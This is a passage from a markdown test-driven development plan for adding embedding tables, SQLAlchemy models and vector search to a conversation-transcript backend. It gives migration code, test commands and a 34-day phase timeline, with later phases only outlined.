def test_embeddings_not_in_api_response():
    """Test embeddings are not exposed via API"""
    # Create conversation with embedding
    # ...

    # Get conversation via API
    response = client.get(f"/conversations/{conv_id}")

    # Embedding should not be in response
    assert "embedding" not in str(response.json())
```

**Success Criteria**:
- All 7+ tests written
- All tests FAIL (RED phase)
- Migration logic needed

**Time Estimate**: 2 hours

---

### Task 2.2: GREEN - Create Alembic Migration

⬜ **Generate migration file**
```bash
cd backend
alembic revision -m "add_embeddings_tables"
```

⬜ **Implement upgrade()**
```python
def upgrade():
    # Create conversation_embeddings table
    op.create_table(
        'conversation_embeddings',
        sa.Column('id', sa.Integer(), nullable=False),
        sa.Column('conversation_id', sa.Integer(), nullable=False),
        sa.Column('embedding', sa.JSON(), nullable=False),
        sa.Column('embedding_model', sa.String(), nullable=False),
        sa.Column('created_at', sa.DateTime(), nullable=False),
        sa.ForeignKeyConstraint(['conversation_id'], ['conversations.id'], ondelete='CASCADE'),
        sa.PrimaryKeyConstraint('id')
    )

    # Create segment_embeddings table
    op.create_table(
        'segment_embeddings',
        sa.Column('id', sa.Integer(), nullable=False),
        sa.Column('segment_id', sa.Integer(), nullable=False),
        sa.Column('embedding', sa.JSON(), nullable=False),
        sa.Column('embedding_model', sa.String(), nullable=False),
        sa.Column('created_at', sa.DateTime(), nullable=False),
        sa.ForeignKeyConstraint(['segment_id'], ['transcript_segments.id'], ondelete='CASCADE'),
        sa.PrimaryKeyConstraint('id')
    )

    # Add indexes for performance
    op.create_index('ix_conversation_embeddings_conversation_id', 'conversation_embeddings', ['conversation_id'])
    op.create_index('ix_segment_embeddings_segment_id', 'segment_embeddings', ['segment_id'])
```

⬜ **Implement downgrade()**
```python
def downgrade():
    # Drop indexes
    op.drop_index('ix_segment_embeddings_segment_id')
    op.drop_index('ix_conversation_embeddings_conversation_id')

    # Drop tables
    op.drop_table('segment_embeddings')
    op.drop_table('conversation_embeddings')
```

⬜ **Run migration**
```bash
alembic upgrade head
```

**Success Criteria**:
- Migration file created
- Tables created successfully
- No data loss
- Tests now PASS (GREEN phase)

**Time Estimate**: 2 hours

---

### Task 2.3: GREEN - Create SQLAlchemy Models

⬜ **Add models to `backend/models.py`**
```python
class ConversationEmbedding(Base):
    __tablename__ = "conversation_embeddings"

    id = Column(Integer, primary_key=True, index=True)
    conversation_id = Column(Integer, ForeignKey("conversations.id", ondelete="CASCADE"), nullable=False)
    embedding = Column(JSON, nullable=False)
    embedding_model = Column(String, nullable=False)
    created_at = Column(DateTime, nullable=False, default=datetime.utcnow)

    # Relationship
    conversation = relationship("Conversation", back_populates="embeddings")


class SegmentEmbedding(Base):
    __tablename__ = "segment_embeddings"

    id = Column(Integer, primary_key=True, index=True)
    segment_id = Column(Integer, ForeignKey("transcript_segments.id", ondelete="CASCADE"), nullable=False)
    embedding = Column(JSON, nullable=False)
    embedding_model = Column(String, nullable=False)
    created_at = Column(DateTime, nullable=False, default=datetime.utcnow)

    # Relationship
    segment = relationship("TranscriptSegment", back_populates="embeddings")
```

⬜ **Add relationships to existing models**
```python
# In Conversation model
class Conversation(Base):
    # ... existing columns ...

    # Add relationship
    embeddings = relationship("ConversationEmbedding", back_populates="conversation", cascade="all, delete-orphan")


# In TranscriptSegment model
class TranscriptSegment(Base):
    # ... existing columns ...

    # Add relationship
    embeddings = relationship("SegmentEmbedding", back_populates="segment", cascade="all, delete-orphan")
```

**Success Criteria**:
- Models created
- Relationships configured
- No breaking changes to existing models

**Time Estimate**: 1 hour

---

### Task 2.4: REFACTOR - Add Helper Methods

⬜ **Add helper methods to models**
```python
# In Conversation model
class Conversation(Base):
    # ... existing ...

    def get_latest_embedding(self) -> Optional[ConversationEmbedding]:
        """Get the most recent embedding for this conversation"""
        if not self.embeddings:
            return None
        return max(self.embeddings, key=lambda e: e.created_at)

    def has_embedding(self, model_name: str = None) -> bool:
        """Check if conversation has an embedding"""
        if model_name:
            return any(e.embedding_model == model_name for e in self.embeddings)
        return len(self.embeddings) > 0


# In TranscriptSegment model
class TranscriptSegment(Base):
    # ... existing ...

    def get_latest_embedding(self) -> Optional[SegmentEmbedding]:
        """Get the most recent embedding for this segment"""
        if not self.embeddings:
            return None
        return max(self.embeddings, key=lambda e: e.created_at)
```

⬜ **Add docstrings**
⬜ **Add type hints**
⬜ **Run tests again**

**Success Criteria**:
- Helper methods added
- Tests still pass (GREEN maintained)
- Code is cleaner

**Time Estimate**: 1 hour

---

### Task 2.5: Phase 2 Verification

⬜ **Run all migration tests**
```bash
pytest backend/tests/test_migrations/ -v
```

⬜ **Run all tests (both modes)**
```bash
HYBRIDRAG_ENABLED=false pytest backend/tests/ -v
HYBRIDRAG_ENABLED=true pytest backend/tests/ -v
```

⬜ **Verify coverage maintained**
```bash
pytest backend/tests/ --cov=backend --cov-fail-under=82
```

⬜ **Test rollback**
```bash
alembic downgrade -1
alembic upgrade head
```

⬜ **Verify data integrity**
```bash
# Check existing conversations are intact
# Check new tables exist
# Check foreign keys work
```

⬜ **Commit changes**
```bash
git add .
git commit -m "Phase 2: Add embeddings tables and models"
```

**Success Criteria**:
- All tests pass (both modes)
- Coverage ≥82%
- Migration is idempotent
- Rollback works
- No data loss

**Time Estimate**: 1.5 hours

---

### Phase 2 Summary

**Total Tasks**: 5
**Estimated Time**: 3 days
**TDD Cycles**: 1 (RED-GREEN-REFACTOR)
**Migration Files**: 1
**Models Added**: 2
**Tests Added**: 7+

**Deliverables**:
- ✅ Alembic migration for embeddings tables
- ✅ `ConversationEmbedding` model
- ✅ `SegmentEmbedding` model
- ✅ Updated relationships in existing models
- ✅ 7+ passing migration tests

**Phase 2 Complete When**:
- All 5 tasks checked off (✅)
- All tests pass (both modes)
- Coverage ≥82%
- Migration is safe and reversible

---

## PHASE 3: Embedding Service (4 days) - TDD CYCLE 3

**Objective**: Generate and store embeddings securely with PII detection

**TDD Cycle**: RED → GREEN → REFACTOR

---

### Task 3.1: RED - Write Embedding Tests

⬜ **Create test file**: `tests/test_services/test_embedding_service.py`

⬜ **Test text embedding**
⬜ **Test dimension validation**
⬜ **Test text sanitization**
⬜ **Test PII detection**
⬜ **Test save embedding to database**
⬜ **Test retrieve embedding from database**
⬜ **Test batch processing**

**NOTE**: Full implementation details for Phase 3-8 tasks would follow the same pattern as Phase 0-2.
Due to space constraints, I'm providing the structure. Each phase follows RED-GREEN-REFACTOR with detailed test cases.

**Success Criteria**:
- All tests written
- All tests FAIL (RED phase)

**Time Estimate**: 2 hours

---

(Continue with tasks 3.2-3.5 following same pattern)

---

## PHASES 4-8: Task Structure

Each remaining phase follows the same structure:
1. RED - Write tests
2. GREEN - Implement functionality
3. REFACTOR - Clean up and optimize
4. Verification - Run all tests, check coverage, commit

**Phase 4: Vector Search (5 days)**
**Phase 5: Search API (4 days)**
**Phase 6: Auto-Embedding (3 days)**
**Phase 7: LLM Security (5 days)**
**Phase 8: Monitoring & Docs (3 days)**

Full task breakdowns available in:
- `hybridrag-tdd-architecture.md` (architecture details)
- `hybridrag-security-requirements.md` (security test details)

---

## Timeline Summary

| Phase | Duration | Start | End |
|-------|----------|-------|-----|
| Phase 0: Regression Tests | 5 days | Day 1 | Day 5 |
| Phase 1: Feature Flags | 2 days | Day 6 | Day 7 |
| Phase 2: Database Schema | 3 days | Day 8 | Day 10 |
| Phase 3: Embedding Service | 4 days | Day 11 | Day 14 |
| Phase 4: Vector Search | 5 days | Day 15 | Day 19 |
| Phase 5: Search API | 4 days | Day 20 | Day 23 |
| Phase 6: Auto-Embedding | 3 days | Day 24 | Day 26 |
| Phase 7: LLM Security | 5 days | Day 27 | Day 31 |
| Phase 8: Monitoring & Docs | 3 days | Day 32 | Day 34 |

**Total: 34 days (7 weeks)**

---

## Critical Reminders

1. **Never skip Phase 0** - It's the foundation
2. **Follow RED-GREEN-REFACTOR** - No exceptions
3. **Both modes must work** - Test in legacy and HybridRAG
4. **Zero data loss** - Test migrations thoroughly
5. **Security first** - Test every OWASP vulnerability
6. **Maintain 82%+ coverage** - No regression
7. **Commit after each phase** - Incremental progress

---

**Document Version**: 1.0
**Last Updated**: 2025-01-15
**Status**: Awaiting approval
